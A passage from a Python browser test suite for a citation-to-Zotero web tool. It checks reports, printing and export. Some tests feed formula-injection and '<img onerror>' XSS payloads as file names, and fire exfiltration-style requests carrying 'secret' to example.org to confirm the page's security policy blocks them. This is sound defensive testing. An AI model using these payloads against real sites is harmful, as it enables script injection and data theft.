    await p.give(('=1+1 & "x".docx', make_docx(['It was measured (Smith 2020), they say.', 'References', '=1+1 Smith J, 2020. Buffer erosion in dilute groundwater.'], headings=(1,))), *((n, fixture(n)) for n in ('fixture-wal.sqlite', 'fixture-wal.sqlite-wal')))
    await analyse(p)
    await take(p, 'Excel workbook')
    await p.need(f"{STATUS}.startsWith('Saved =1+1')", 'the workbook')
    sheets, formulas = sheets_of((await p.saved())[1])
    p.check('words that begin as a formula are words', [formulas, sheets['About'][0]['B']], [0, '=1+1 & "x".docx'])

    # --- the report ----------------------------------------------------------------------------
    await p.reload()
    await p.press(act('example'))
    await p.need(DONE, 'the example, analysed')
    await p.press(card('Ferreira 2014', act('leave')))
    await save(p)
    await p.press(act('report', SAVED))
    await p.need("document.getElementById('zfReport').open && document.getElementById('zfReportView').contentDocument.querySelector('h1')", 'the report')
    page = "document.getElementById('zfReportView').contentDocument"
    p.check('the report: what it is of, how far it has come', await p.ev(f"[{page}.querySelector('h1').textContent, {page}.querySelector('.lead').textContent, [...{page}.querySelectorAll('.facts th')].map((e) => e.textContent)]"), [
        'The citations of example.docx', '10 references in 12 citations: 5 linked to an item of the Zotero library, 4 open, 1 left as text.', ['Library', 'Matching', 'Made', 'By']])
    p.check('... in its parts, each with its number', await p.ev(f"[...{page}.querySelectorAll('h2')].map((h) => h.textContent)"), [
        'The copy with Zotero citations', 'Open4', 'Linked5', 'Left as text1', 'Cited, and not in the reference list2', 'In the reference list, and cited nowhere2', 'Cited, and not in the library1'])
    p.check('... nothing in it wider than it', await p.ev(f"{page}.documentElement.scrollWidth <= {page}.documentElement.clientWidth"))
    p.check('... and no script', await p.ev(f"{page}.querySelectorAll('script, [onclick], [onload]').length"), 0)
    await p.ev("void (window.__printed = 0, document.getElementById('zfReportView').contentWindow.print = () => { window.__printed++; })")
    await p.ev("window.addEventListener('keydown', (ev) => { window.__stopped = ev.defaultPrevented; })")
    await p.press('#zfReportPrint')
    await p.says('it is printed by itself, and the button keeps the keyboard', "[__printed, document.activeElement.id]", [1, 'zfReportPrint'])
    await p.key('p', mods=META)
    await p.says('... by the browser\'s own keys too, while it is open, and by them the page is not', '[__printed, __stopped]', [2, True])
    await p.press('#zfReportView')
    await p.need("document.activeElement.id === 'zfReportView'", 'the keyboard in the report')
    await p.key('p', mods=CTRL)
    await p.says('... and with the keyboard in the report', '__printed', 3)
    await p.press('#zfReportView')
    await p.key('Escape')
    await p.says('where Escape closes it as well', "document.getElementById('zfReport').open", False)
    await p.press(act('report', SAVED))
    await p.press(act('reportSave'))
    name, data = await p.saved()
    p.check('it can be kept as a web page, whole in one file', [name, data.decode().startswith('<!doctype html>'), re.findall(r'(?:src|href)="[^"]*"|url\(|@import', data.decode()), "content=\"default-src 'none'; " in data.decode()], ['example_report.html', True, [], True])
    await p.press(act('reportClose'))
    await p.says('the × closes it', "document.getElementById('zfReport').open", False)
    await p.give(('<img src=x onerror=alert(1)>.docx', make_docx(['It was measured (<img src=x onerror=alert(1)> 2020; Smith 2020), they say (O\'Neil & "Fox" 2019).'])), *((n, fixture(n)) for n in ('fixture-wal.sqlite', 'fixture-wal.sqlite-wal')))
    await analyse(p)
    await take(p, 'Report…')
    await p.need(f"{page}.querySelector('h1') && {page}.querySelector('h1').textContent.includes('onerror')", 'the report of it')
    p.check('names and words that look like markup are words', await p.ev(f"[{page}.querySelectorAll('img').length, document.querySelectorAll('#zf img[src=x]').length]"), [0, 0])


# ---------------------------------------------------------------------------
# On paper
# ---------------------------------------------------------------------------
# What there is in view of what is there to be pressed. The places are words too, and a tick says how it stands.
PRESSED = "[...document.querySelectorAll('.zf-main :is(button, input, select, a)')].filter((e) => e.checkVisibility() && !e.matches('.zf-link, .zf-chip, .zf-look input, .zf-refs a')).map((e) => e.id || e.className || e.tagName)"
ON_PAPER = "document.querySelector('.zf-main').dataset.paper"


async def part_paper(p):
    names = [f'{a}{b}son' for a in ('An', 'Ber', 'Carl', 'Dan', 'Erik', 'Fred', 'Gus', 'Hen', 'Ivar', 'Jan') for b in ('ders', 'ts', 'ls', 'iels', 'ks', 'rs')]
    texts = [f'It was measured ({n} 2019), as was done before ({n} 2019; Smith 2020).' for n in names]
    await open_fixture(p, 'long.docx', make_docx([*texts, 'References', SMITH, *(f'{n} A, 2019. The measuring of it. Journal of Things 1, 2–3.' for n in names)], headings=(len(texts),)))
    await analyse(p)
    await tab(p, 'all')
    p.check('a table of several sheets is printed whole, and says of which document it is', [await p.paper() > 3, await p.ev(ON_PAPER)], [True, 'long.docx: All citations'])
    await p.medium('print')
    p.check('... at its head', (await p.ev("getComputedStyle(document.querySelector('.zf-main'), '::before').content")).strip('"'), 'long.docx: All citations')
    p.check('... with nothing that is there to be pressed, and no filter that leaves nothing out', await p.ev(PRESSED), [])
    p.check('... the words of its headings in place of buttons, which are not drawn on the sheets after the first', await p.ev("[...document.querySelectorAll('#zfAll th')].map((e) => [getComputedStyle(e, '::before').content.replaceAll('\"', ''), e.querySelector('button') ? e.querySelector('button').checkVisibility() : false])"),
            [['Where', False], ['Reference', False], ['State', False], ['Zotero item', False]])
    p.check('... and no wider than the paper', await p.ev("document.documentElement.scrollWidth <= document.documentElement.clientWidth"))
    await p.medium('')
    await choose_option(p, 'zfAllKind', 'ok')
    await p.medium('print')
    p.check('a filter in use is printed: it says what is left out', await p.ev("[...document.querySelectorAll('#zfAllBar label')].map((e) => [e.checkVisibility(), e.querySelector('select').selectedOptions[0].textContent])"), [[True, 'Resolved (60)']])
    await p.medium('')
    # (Safari leaves out of the paper what it has not drawn for being off the screen: a card, a paragraph of the text)
    undrawn = "[...document.querySelectorAll('.zf-item, .zf-p')].filter((e) => e.getClientRects().length && getComputedStyle(e).contentVisibility !== 'visible').length"
    for name in ('review', 'doc', 'linked', 'refs'):
        await tab(p, name)
        await p.medium('print')
        p.check(f'the tab {name}: nothing to press on it, and all of it drawn', [await p.ev(PRESSED), await p.ev(undrawn)], [[], 0])
        await p.medium('')
    await save(p)
    await p.medium('print')
    p.check('the tab saved: nothing to press on it', await p.ev(PRESSED), [])
    await p.medium('')
    await tab(p, 'help')
    p.check('the Help is of no document', [await p.paper() > 2, await p.ev(ON_PAPER)], [True, ''])

    # --- the report, while it is open ------------------------------------------------
    await take(p, 'Report…')
    await p.need("document.getElementById('zfReportView').contentDocument.querySelector('footer')", 'the report')
    p.check('the report is what is printed while it is open, whole', await p.paper() > 3)
    await p.medium('print')
    await p.ev("window.dispatchEvent(new Event('beforeprint'))")
    whole = "(() => { const v = document.getElementById('zfReportView'); const d = v.contentDocument.documentElement; return [document.querySelector('.zf-main').checkVisibility(), document.querySelector('.zf-dialog-head').checkVisibility(), v.clientHeight >= d.scrollHeight]; })()"
    p.check('... and nothing beside it', await p.ev(whole), [False, False, True])
    await p.medium('')
    await p.ev("window.dispatchEvent(new Event('afterprint'))")
    p.check('... after which the box is as it was', await p.ev("[document.getElementById('zfReportView').style.height, document.getElementById('zfReport').getBoundingClientRect().height <= innerHeight]"), ['', True])

    # --- and in a narrow window: a row is a paragraph ------------------------------------
    await p.size(390, 844)
    page = "document.getElementById('zfReportView').contentDocument"
    row = f"[...{page}.querySelectorAll('.rows tbody tr')].find((r) => r.textContent.includes('SMITH020'))"
    await p.says('on a phone the cells of a row stand under one another, each with what it is', f"[...{row}.children].filter((c) => c.textContent).map((c) => [Math.round(c.getBoundingClientRect().left), getComputedStyle(c, '::before').content.replace(/^(?:normal|none)$|[\" ]/g, '')])",
                 [[16, ''], [16, ''], [16, ''], [16, 'Thelinkrestson:'], [16, 'Lookedover:']])
    p.check('... no word cut in two for want of room, and nothing wider than the window', await p.ev(f"[{page}.documentElement.scrollWidth <= {page}.documentElement.clientWidth, {row}.children[0].getClientRects()[0].height < 25]"), [True, True])
    p.check('... the × in the corner', await p.ev("(() => { const x = document.querySelector('#zfReport .zf-dialog-close').getBoundingClientRect(); const b = document.getElementById('zfReportPrint').getBoundingClientRect(); return [innerWidth - x.right < 20, x.bottom <= b.top + 1]; })()"), [True, True])
    await p.press(act('reportClose'))
    await p.size(390, 844, True)
    if await p.ev("matchMedia('(hover: none) and (pointer: coarse)').matches"):
        await take(p, 'Report…')
        await p.ev("void (URL.createObjectURL = ((own) => (blob) => { window.__alone = blob; return own.call(URL, blob); })(URL.createObjectURL), window.open = (url) => { window.__opened = url.slice(0, 5); })")
        p.check('where a frame cannot be printed the report is opened by itself, and the button says so', await p.ev("document.getElementById('zfReportPrint').textContent"), 'Open it to print or share')
        await p.press('#zfReportPrint')
        p.check('... all of it', await p.ev("(async () => [window.__opened, (await window.__alone.text()).length === document.getElementById('zfReportView').srcdoc.length])()"), ['blob:', True])


# ---------------------------------------------------------------------------
# The parts of the page
# ---------------------------------------------------------------------------
SHORT = "(document.getElementById('zfShort') && !document.getElementById('zfShort').hidden && document.getElementById('zfShort').getClientRects().length > 0)"


async def part_parts(p):
    names = await p.ev("[...document.querySelectorAll('script[src], link[rel=\"stylesheet\"]')].map((e) => new URL(e.src || e.href).pathname.split('/').pop())")

    # --- a request to anybody else is refused by the browser itself --------------------
    # What it refuses it tells the page of, with the line of the page's rule it went by. (The form last: one that may be sent takes the page away.)
    tries = {
        'connect-src': "fetch('https://example.org/?text=secret').catch(() => 0)",
        'img-src': "Object.assign(new Image(), { src: 'https://example.org/x.png?text=secret' })",
        'script-src-elem': "document.head.append(Object.assign(document.createElement('script'), { src: 'https://example.org/x.js' }))",
        'frame-src': "document.body.append(Object.assign(document.createElement('iframe'), { src: 'https://example.org/' }))",
        'form-action': "((form) => { document.body.append(form); form.submit(); })(Object.assign(document.createElement('form'), { action: 'https://example.org/' }))",
    }
    await p.ev("void (window.__refused = [], document.addEventListener('securitypolicyviolation', (e) => window.__refused.push(e.effectiveDirective)))")
    for js in tries.values():
        await p.ev(f'void ({js})')
    await p.says('the page can send nothing to anybody else: no request, picture, script, frame or form', '[...window.__refused].sort()', sorted(tries))
    p.took()

    # --- each part of the page in turn does not come ---------------------------------------
    silent = []
    for name in names:
        await p.without(name)
        await p.go(need="document.getElementById('zfShort')")
        if not await p.settle(SHORT, True, 3):
            silent.append(name)
    p.check(f'without any one of its {len(names)} parts the page says that something is wanting', silent, [])
    p.took()

    # --- each in turn comes empty, which is no error of its tag -----------------------------
    silent = []
    for name in names:
        await p.without(name, empty=True)
        await p.go(need='true')
        if not await p.settle(SHORT, True, 3):
            silent.append(name)
    p.check('... or came empty, but for two that dress what the page can do without', silent, ['kvot-fullwin.css', 'kvot-info.css'])
    p.took()
    await p.without(None)
    await p.press('#zfShortAgain')
    await p.says('Load it again brings the whole page', f"typeof ZFPage === 'object' && !{SHORT}")
    p.took()

    # --- an address into the Help ------------------------------------------------------------------
    await p.go('about:blank', 'true')
    await p.go(f'{URL}#help-names')
    await p.says('an address may lead to a place in the Help', f"[{TAB}, document.activeElement.id]", ['help', 'help-names'])
    p.check('... which says which version of the page it is', await p.ev("/^\\d{4}-\\d\\d-\\d\\d$/.test(document.getElementById('zfVersion').textContent)"))
    await p.go('about:blank', 'true')
    await p.go(f'{URL}#help-nothing', 'true')
    p.check('... and one to a place that is not there leads to the page', await p.ev(f"[typeof ZFPage === 'object' && {TAB}, {SHORT}]"), ['review', False])


async def part_later(p):
    """What the page asks for when it is wanted, and does not get, or late: the reader of the library, the example, and the writer of workbooks."""
    document = opening('own.docx', make_docx(['One line (Smith 2020).']))
    library = opening('fixture-wal.sqlite', fixture('fixture-wal.sqlite'))
    for name in ('zotero.sqlite', 'zotero.sqlite-wal'):
        await p.put(f'lib/{name}', fixture(name.replace('zotero.', 'fixture-wal.')))
    folder = f"""(async () => {{ const till = async (so) => {{ while (!so()) await new Promise((go) => {{ setTimeout(go, 10); }}); }};
      __slow = /^zotero/; __picks.folder = 'lib'; document.querySelector('{act('openFolder')}').click(); await till(() => ZFPage.getState().busy);
      await __let(); __here.add('zotero.sqlite').add('zotero.sqlite-wal'); await till(() => ZFPage.getState().db); }})()"""
    await p.without('sql-wasm.wasm')
    await p.give(('fixture.docx', fixture('fixture.docx')))
    await p.give(*((n, fixture(n)) for n in ('fixture-wal.sqlite', 'fixture-wal.sqlite-wal')))
    said = await p.ev(f"[{STATUS}, ZFPage.getState().doc.name, ZFPage.getState().db]")
    p.check('a library that cannot be read for want of what reads it: why, and the way to try again', [said[0].startswith('fixture-wal.sqlite: '), said[0].endswith(' Try again'), said[1:]], [True, True, ['fixture.docx', None]])
    p.note(said[0])
    await p.without(None)
    await p.press(act('tryAgain'))
    await p.says('... which works when it is there', f"[{STATUS}, ZFPage.getState().db && ZFPage.getState().db.walName]", ['Press Analyse.', 'fixture-wal.sqlite-wal'])
    p.took()

    # --- a slow connection, and one that goes silent ----------------------------------------
    # The reader of the library comes in twelve pieces, a quarter of a second between them, or in three and then no more. The page's
    # while is 30 s; here it is 2 s. With a sum to be checked by, the browser hands on nothing before the end: so does this one.
    slow = """((pieces) => {
      const [get, wait] = [window.fetch, window.setTimeout];
      window.setTimeout = (f, ms, ...a) => wait(f, ms === 30000 ? 2000 : ms, ...a);
      window.fetch = async (url, how = {}) => {
        if (!String(url).includes('sql-wasm.wasm')) return get(url, how);
        const all = new Uint8Array(await (await get(url)).arrayBuffer());
        const size = Math.ceil(all.length / 12);
        let k = 0;
        const body = new ReadableStream({ async pull(to) {
          await new Promise((go, stop) => { how.signal.addEventListener('abort', () => stop(how.signal.reason)); if (k < pieces || k === 12) wait(go, 250); });
          if (k === 12) to.close(); else to.enqueue(all.slice(k * size, ++k * size));
        } });
        return new Response(how.integrity ? await new Response(body).arrayBuffer() : body);
      };
    })"""
    silent = 'fixture-wal.sqlite: The part of this page that reads databases could not be loaded (it stopped coming). Look to your connection, and open the library again. Try again'
    for pieces, label, want in (
            (12, 'on a slow connection the reader of the library is waited for as long as something of it comes', 'Press Analyse.'),
            (3, '... and given up when nothing more does', silent), (0, '... or nothing at all', silent)):
        await p.reload()
        await p.ev(f'{slow}({pieces})')
        await p.give(('fixture.docx', fixture('fixture.docx')))
        await p.ev(f'void {library}')
        await p.says(label, STATUS, want)
    await p.reload()
    await p.without('sql-wasm.wasm', empty=True)
    await p.give(('fixture-wal.sqlite', fixture('fixture-wal.sqlite')))
    p.check('... one that comes empty is said not to have come', (await p.ev(STATUS)).startswith('fixture-wal.sqlite: The part of this page that reads databases could not be loaded ('))
    await p.without(None)
    p.took()

    # --- the example comes when a file of one's own has been opened -------------------------
    held = """void ((get) => { window.fetch = (url, how) => (!String(url).includes('example.docx') ? get(url, how)
      : new Promise((come) => { window.__let = async () => { come(await get(url, how)); await new Promise((r) => setTimeout(r, 400)); }; })); })(window.fetch)"""
    for label, meanwhile, want in (
            ('the example does not take the place of a document opened while it came', f'(async () => {{ await {document}; await __let(); }})()', ['own.docx', None, 'Now open your Zotero library.']),
            ('... or that is being opened as it comes', during('ZFDocx', 'open', '__let()', document), ['own.docx', None, 'Now open your Zotero library.']),
            ('... or that has to be fetched itself', f"(async () => {{ void {opening('slow.docx', make_docx(['One line (Smith 2020).']))}; await __let(); __here.add('slow.docx'); }})()", ['slow.docx', None, 'Now open your Zotero library.']),
            ('... nor of a library', f'(async () => {{ await {library}; await __let(); }})()', [None, 'fixture-wal.sqlite', 'Now open the Word document.']),
            ('... nor of a folder that is being read as it comes', folder, [None, 'zotero.sqlite', 'Now open the Word document.'])):
        await p.reload()
        await p.ev(SLOW)
        await p.ev(held)
        await p.press(act('example'))
        await p.need('window.__let', 'the request for it')
        await p.ev(meanwhile)
        p.check(label, await p.settle(f"(() => {{ const {{ doc, db }} = ZFPage.getState(); return [doc && doc.name, db && db.name, {STATUS}]; }})()", None, 0.5), want)
    await open_fixture(p)

    # --- the writer of workbooks ---------------------------------------------------------------
    await analyse(p)
    wanting = 'The workbook could not be made: the part that writes Excel files did not come. Save as CSV, or try again.'
    await p.without('xlsxwrite.js')
    await take(p, 'Excel workbook')
    await p.says('without the part that writes Excel files that is said, with what to do', STATUS, wanting)
    await take(p, 'CSV')
    await p.says('... which works', f"{STATUS}.startsWith('Saved fixture_zoterify.csv')")
    await p.without('xlsxwrite.js', empty=True)
    await take(p, 'Excel workbook')
    await p.says('... it is said also when it comes empty', STATUS, wanting)
    await p.without(None)
    await p.ev("void (document.head.append = (s) => { window.__let = () => { delete document.head.append; document.head.append(s); }; })")
    await take(p, 'Excel workbook')
    await p.need('window.__let', 'the request for it')
    await p.give(('other.docx', make_docx(['Another (Smith 2020).'])))
    await p.ev('window.__let()')
    await p.says('... and asked for again each time; and the workbook is of what was analysed when it was asked for', f"{STATUS}.startsWith('Saved fixture_zoterify.xlsx')")
    p.took()


PARTS = {'check': part_check, 'held': part_held, 'saved': part_saved, 'place': part_place, 'numbers': part_numbers, 'apart': part_apart, 'told': part_told, 'looked': part_looked,
         'again': part_again, 'kept': part_kept, 'storage': part_storage, 'decisions': part_decisions, 'prefer': part_prefer, 'given': part_given, 'paper': part_paper, 'parts': part_parts,
         'later': part_later}

if __name__ == '__main__':
    sys.exit(asyncio.run(run_parts(PARTS, [a for a in sys.argv[1:] if not a.startswith('-')], before={'kept': SHUT, 'storage': MUTE})))
